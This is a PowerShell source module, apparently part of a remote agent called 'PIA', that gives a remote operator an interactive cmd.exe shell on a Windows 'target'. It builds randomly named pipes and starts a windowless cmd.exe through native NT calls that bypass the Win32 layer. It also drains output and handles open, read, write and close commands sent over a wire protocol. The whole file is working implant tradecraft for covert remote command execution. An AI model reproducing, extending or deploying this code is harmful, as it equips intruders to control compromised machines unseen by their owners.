    # ── 70-shell.ps1 ─ the shell: cmd.exe on anonymous pipes ──────────────────────
    # PIA's Windows shell with the Win32 layer removed: two named pipes made with
    # NtCreateNamedPipeFile, a cmd.exe started with NtCreateUserProcess - a console with
    # no window, and ONLY its two pipe ends inherited - output drained with NtReadFile.
    # The operator's UTF-8 is transcoded to and from the console's OEM code page, which
    # is what cmd.exe writes on a pipe.
    #
    # A shell is a slot 0..255 (the id on the wire):
    #   proc  the process handle · in  its stdin (our write end) · out  its stdout (our
    #   read end) · dec  the code-page decoder, which keeps split characters between reads

    $script:shells = @{}
    # The console code page, out of the registry (the one a new console starts with).
    function Get-OemEncoding {
        $cp = -1
        $v = Reg-ReadString 'SYSTEM\CurrentControlSet\Control\Nls\CodePage' 'OEMCP' 0
        if ($v) { $cp = Digits-Int $v 10 }
        if ($cp -lt 1) { $cp = 437 }
        return @(CallStatic $utf8 'GetEncoding' @([int]$cp))[0]
    }

    # One anonymous pipe: the READ end is the pipe's server instance, the WRITE end the
    # client. Each end is inheritable or not as asked. $null on failure.
    function New-Pipe([bool]$inhRead, [bool]$inhWrite) {
        $hex = ''
        foreach ($b in (Rand-Bytes 8)) { $hex = $hex + $b.ToString('x2') }
        $us = New-UnicodeString ('\Device\NamedPipe\' + $hex)
        $iosb = New-Iosb
        $h = New-Object 'byte[]' $ptrSize
        # the default wait (120 s): a NULL timeout is refused
        $to = MemAlloc 8
        MemWrBytes $to 0 ([BitConverter]::GetBytes([int64]-1200000000))
        $aR = 0x40
        if ($inhRead) { $aR = $aR + 2 }
        $oa = New-ObjectAttributes $us ([uint32]$aR) ([IntPtr]::Zero)
        # FILE_GENERIC_READ · share read+write (the client's write needs both) · FILE_CREATE ·
        # synchronous I/O · a byte stream in queued mode · one instance · 256 KiB of buffer.
        # Only the INBOUND quota may be set on an inbound pipe.
        $st = [int](Nc $K.npf @([byte[]]$h, [uint32]1179785, [IntPtr]$oa, [byte[]]$iosb, [uint32]3, [uint32]2, [uint32]32, [uint32]0, [uint32]0, [uint32]0, [uint32]1, [uint32]262144, [uint32]0, [IntPtr]$to))
        MemFree $oa
        if ($st -lt 0) { MemFree $us; MemFree $to; return $null }
        $read = (RdPtr $h 0)
        $aW = 0x40
        if ($inhWrite) { $aW = $aW + 2 }
        $oa = New-ObjectAttributes $us ([uint32]$aW) ([IntPtr]::Zero)
        # FILE_GENERIC_WRITE · share read · synchronous · not a directory
        $st = [int](Nc $K.opf @([byte[]]$h, [uint32]1179926, [IntPtr]$oa, [byte[]]$iosb, [uint32]1, [uint32]96))
        MemFree $oa
        MemFree $us
        MemFree $to
        if ($st -lt 0) { Nt-Close $read; return $null }
        return @{ read = $read; write = (RdPtr $h 0) }
    }

    # cmd.exe over the two pipes. The process handle, or $null (the pipes stay open for
    # the caller to close). $childStdin / $childStdout are the child's ends.
    # The shape is the one CreateProcessW gives a CREATE_NO_WINDOW child with redirected
    # standard handles. Every detail below was needed for cmd.exe to come up clean:
    #   - ConsoleHandle = CONSOLE_CREATE_NO_WINDOW (-3): the child brings up a console of its
    #     own (a conhost with no window) when it first touches a console function
    #   - STARTF_USESTDHANDLES: without it that new console REPLACES the pipe handles
    #   - a window title and a quoted command line: without them cmd.exe prints
    #     "Not enough memory resources are available" before its first prompt
    #   - MAXIMUM_ALLOWED and a 0x58 / 0x3C PS_CREATE_INFO: anything else is refused
    function Start-ShellProcess([IntPtr]$childStdin, [IntPtr]$childStdout) {
        $root = Peb-Env 'SystemRoot'
        if ($root -eq '') { $root = 'C:\Windows' }
        $win = $root + '\System32\cmd.exe'
        $imgU = New-UnicodeString $win
        $cmdU = New-UnicodeString ('"' + $win + '"')
        $ntU = New-UnicodeString ('\??\' + $win)
        $zero = [IntPtr]::Zero
        $ppOut = New-Object 'byte[]' $ptrSize
        $envp = MemRdPtr $script:params (Off-Peb 128 72)
        $st = [int](Nc $K.cpp @([byte[]]$ppOut, [IntPtr]$imgU, [IntPtr]$zero, [IntPtr]$zero, [IntPtr]$cmdU, [IntPtr]$envp, [IntPtr]$imgU, [IntPtr]$zero, [IntPtr]$zero, [IntPtr]$zero, [uint32]1))
        MemFree $imgU
        MemFree $cmdU
        if ($st -lt 0) { MemFree $ntU; return $null }
        $pp = (RdPtr $ppOut 0)
        # CONSOLE_CREATE_NO_WINDOW (-3). (-1 is a detached process, -2 a NEW console with
        # a window: the constant that shows a console window on the target's desktop.)
        MemWrPtr $pp (Off-Peb 16 16) ([IntPtr](-3))
        MemWrPtr $pp (Off-Peb 32 24) $childStdin
        MemWrPtr $pp (Off-Peb 40 28) $childStdout
        MemWrPtr $pp (Off-Peb 48 32) $childStdout
        MemWr32 $pp (Off-Peb 164 104) ((MemRd32 $pp (Off-Peb 164 104)) -bor 256)    # STARTF_USESTDHANDLES
        # the attribute list: the image, and the ONLY two handles the child inherits
        $list = MemAlloc (2 * $ptrSize)
        if ($is64) { MemWr64 $list 0 (PtrToU64 $childStdin); MemWr64 $list 8 (PtrToU64 $childStdout) }
        else { MemWr32 $list 0 ([int]$childStdin.ToInt32()); MemWr32 $list 4 ([int]$childStdout.ToInt32()) }
        $aSz = $ptrSize + 8 * $ptrSize
        $attr = MemAlloc $aSz
        MemWrPtr $attr 0 (U64ToPtr ([uint64]$aSz))
        MemWrPtr $attr $ptrSize (U64ToPtr 0x00020005)                               # PS_ATTRIBUTE_IMAGE_NAME
        # the image name's byte length, without its NUL (the UNICODE_STRING's own Length)
        MemWrPtr $attr (2 * $ptrSize) (U64ToPtr ([uint64](MemRdU16 $ntU 0)))
        MemWrPtr $attr (3 * $ptrSize) (PtrAdd $ntU 16)
        MemWrPtr $attr (4 * $ptrSize) $zero
        $o = $ptrSize + 4 * $ptrSize
        MemWrPtr $attr $o (U64ToPtr 0x0002000B)                                     # PS_ATTRIBUTE_HANDLE_LIST
        MemWrPtr $attr ($o + $ptrSize) (U64ToPtr ([uint64](2 * $ptrSize)))
        MemWrPtr $attr ($o + 2 * $ptrSize) $list
        MemWrPtr $attr ($o + 3 * $ptrSize) $zero
        $ci = MemAlloc 128
        $ciSize = 88
        if (-not $is64) { $ciSize = 60 }
        MemWrPtr $ci 0 (U64ToPtr ([uint64]$ciSize))
        $ph = New-Object 'byte[]' $ptrSize
        $th = New-Object 'byte[]' $ptrSize
        $st = [int](Nc $K.cup @([byte[]]$ph, [byte[]]$th, [uint32]0x02000000, [uint32]0x02000000, [IntPtr]$zero, [IntPtr]$zero, [uint32]4, [uint32]0, [IntPtr]$pp, [IntPtr]$ci, [IntPtr]$attr))
        $proc = $null
        if ($st -eq 0) {
            $proc = (RdPtr $ph 0)
            Nt-Close (RdPtr $th 0)
        }
        MemFree $attr
        MemFree $list
        MemFree $ci
        $null = Nc $K.dpp @([IntPtr]$pp)
        MemFree $ntU
        return $proc
    }

    # Tears a slot down: the process (PIA's Close terminates it), then the handles.
    function Close-ShellSlot($sh) {
        if ($sh.proc -ne [IntPtr]::Zero) { $null = Nc $K.term @([IntPtr]$sh.proc, [int]0); Nt-Close $sh.proc; $sh.proc = [IntPtr]::Zero }
        if ($sh.in -ne [IntPtr]::Zero) { Nt-Close $sh.in; $sh.in = [IntPtr]::Zero }
        if ($sh.out -ne [IntPtr]::Zero) { Nt-Close $sh.out; $sh.out = [IntPtr]::Zero }
    }
    function Drop-Shell([int]$id) {
        $sh = $script:shells[$id]
        if ($sh) { Close-ShellSlot $sh; $script:shells.Remove($id) }
    }

    # ── the four commands ─────────────────────────────────────────────────────────
    # OpenShell → [status 0][id u64]; the id is the first free slot.
    function Shell-Open {
        $oem = Get-OemEncoding
        $stdin = New-Pipe $true $false
        if (-not $stdin) { return (Join-Bytes @((U32Bytes 1))) }
        $stdout = New-Pipe $false $true
        if (-not $stdout) { Nt-Close $stdin.read; Nt-Close $stdin.write; return (Join-Bytes @((U32Bytes 1))) }
        $proc = Start-ShellProcess $stdin.read $stdout.write
        # the child owns its ends from here on; ours would keep the pipes from closing
        Nt-Close $stdin.read
        Nt-Close $stdout.write
        if (-not $proc) { Nt-Close $stdin.write; Nt-Close $stdout.read; return (Join-Bytes @((U32Bytes 1))) }
        $id = -1
        for ($i = 0; $i -lt 256; $i++) { if (-not $script:shells.ContainsKey($i)) { $id = $i; break } }
        if ($id -lt 0) { Close-ShellSlot @{ proc = $proc; in = $stdin.write; out = $stdout.read }; return (Join-Bytes @((U32Bytes 1))) }
        $script:shells[$id] = @{ proc = $proc; in = $stdin.write; out = $stdout.read; dec = (@(CallInst $oem 'GetDecoder' $null)[0]) }
        return ,(Join-Bytes @((U32Bytes 0), (U64Bytes ([uint64]$id))))
    }
    # Is the process still running? (a wait with no timeout)
    function Shell-Running([IntPtr]$proc) {
        $tp = MemAlloc 8
        $w = [int](Nc $K.wfs @([IntPtr]$proc, [byte]0, [IntPtr]$tp))
        MemFree $tp
        return ($w -eq 0x102)
    }
    # Everything cmd.exe has written since the last read, as UTF-8 bytes, and
    # $script:drainDead = the shell is gone. The pipe is asked first, so a read never
    # blocks: what its state says is there is read, nothing more.
    function Shell-Drain($sh) {
        $parts = New-Object 'System.Collections.ArrayList'
        $buf = New-Object 'byte[]' 65536
        $q = New-Object 'byte[]' 40
        $zero = [IntPtr]::Zero
        $script:drainDead = $false
        while ($true) {
            $iosb = New-Iosb
            $st = [int](Nc $K.qif @([IntPtr]$sh.out, [byte[]]$iosb, [byte[]]$q, [uint32]40, [int]24))
            if ($st -lt 0) { $script:drainDead = $true; break }
            # FILE_PIPE_LOCAL_INFORMATION: ReadDataAvailable @20 · NamedPipeState @32
            # (1 disconnected · 2 listening · 3 connected · 4 closing = the child's end is gone)
            $avail = [int](RdU32 $q 20)
            $state = (RdU32 $q 32)
            if ($avail -eq 0) {
                if ($state -ne 3) { $script:drainDead = $true }
                elseif (-not (Shell-Running $sh.proc)) { $script:drainDead = $true }
                break
            }
            if ($avail -gt 65536) { $avail = 65536 }
            $iosb = New-Iosb
            $st = [int](Nc $K.rdf @([IntPtr]$sh.out, [IntPtr]$zero, [IntPtr]$zero, [IntPtr]$zero, [byte[]]$iosb, [byte[]]$buf, [uint32]$avail, [IntPtr]$zero, [IntPtr]$zero))
            if ($st -lt 0) { $script:drainDead = $true; break }
            $got = [int](Iosb-Info $iosb)
            if ($got -eq 0) { break }
            $chars = New-Object 'char[]' (2 * $got)
            $cn = [int](@(CallInst $sh.dec 'GetChars' @([byte[]]$buf, [int]0, [int]$got, [char[]]$chars, [int]0, $false))[0])
            if ($cn -gt 0) { $null = $parts.Add([byte[]](@(CallInst $enc 'GetBytes' @([char[]]$chars, [int]0, [int]$cn))[0])) }
        }
        return ,(Join-Bytes $parts)
    }
    # ReadShell → [status 0][UTF-8 output]; status 1 when the id was never opened or the
    # shell has died (the panel opens a fresh one). A dead shell's last output is still
    # delivered once, with the slot gone afterwards.
    function Shell-Read([uint64]$id) {
        if ($id -gt 255) { return (Join-Bytes @((U32Bytes 1))) }
        $sh = $script:shells[[int]$id]
        if (-not $sh) { return (Join-Bytes @((U32Bytes 1))) }
        $out = Shell-Drain $sh
        $status = 0
        if ($script:drainDead) { Drop-Shell ([int]$id); $status = 1 }
        if ($out.Length -eq 0 -and $status -eq 1) { return (Join-Bytes @((U32Bytes 1))) }
        $r = New-Object 'System.Collections.ArrayList'
        $null = $r.Add((U32Bytes ([uint32]$status)))
        if ($out.Length -gt 0) { $null = $r.Add($out) }
        return ,(Join-Bytes $r)
    }
    # WriteShell: UTF-8 input (trailing NULs dropped), → [status 0].
    function Shell-Write([uint64]$id, [byte[]]$data, [int]$off, [int]$len) {
        if ($id -gt 255) { return (Join-Bytes @((U32Bytes 1))) }
        $sh = $script:shells[[int]$id]
        if (-not $sh) { return (Join-Bytes @((U32Bytes 1))) }
        while ($len -gt 0 -and $data[($off + $len - 1)] -eq 0) { $len-- }
        if ($len -gt 0) {
            $oem = Get-OemEncoding
            $bytes = [byte[]]@(CallInst $oem 'GetBytes' @([string](S8 (Slice $data $off $len))))[0]
            $iosb = New-Iosb
            $zero = [IntPtr]::Zero
            $st = [int](Nc $K.wrf @([IntPtr]$sh.in, [IntPtr]$zero, [IntPtr]$zero, [IntPtr]$zero, [byte[]]$iosb, [byte[]]$bytes, [uint32]$bytes.Length, [IntPtr]$zero, [IntPtr]$zero))
            if ($st -lt 0) { Drop-Shell ([int]$id); return (Join-Bytes @((U32Bytes 1))) }
        }
        return (Join-Bytes @((U32Bytes 0)))
    }
    # CloseShell → [status 0] (an id that was never open is no error).
    function Shell-Close([uint64]$id) {
        if ($id -le 255) { Drop-Shell ([int]$id) }
        return (Join-Bytes @((U32Bytes 0)))
    }
    # Every shell at once (the agent is exiting).
    function Shell-CloseAll {
        foreach ($id in @($script:shells.Keys)) { Drop-Shell ([int]$id) }
    }
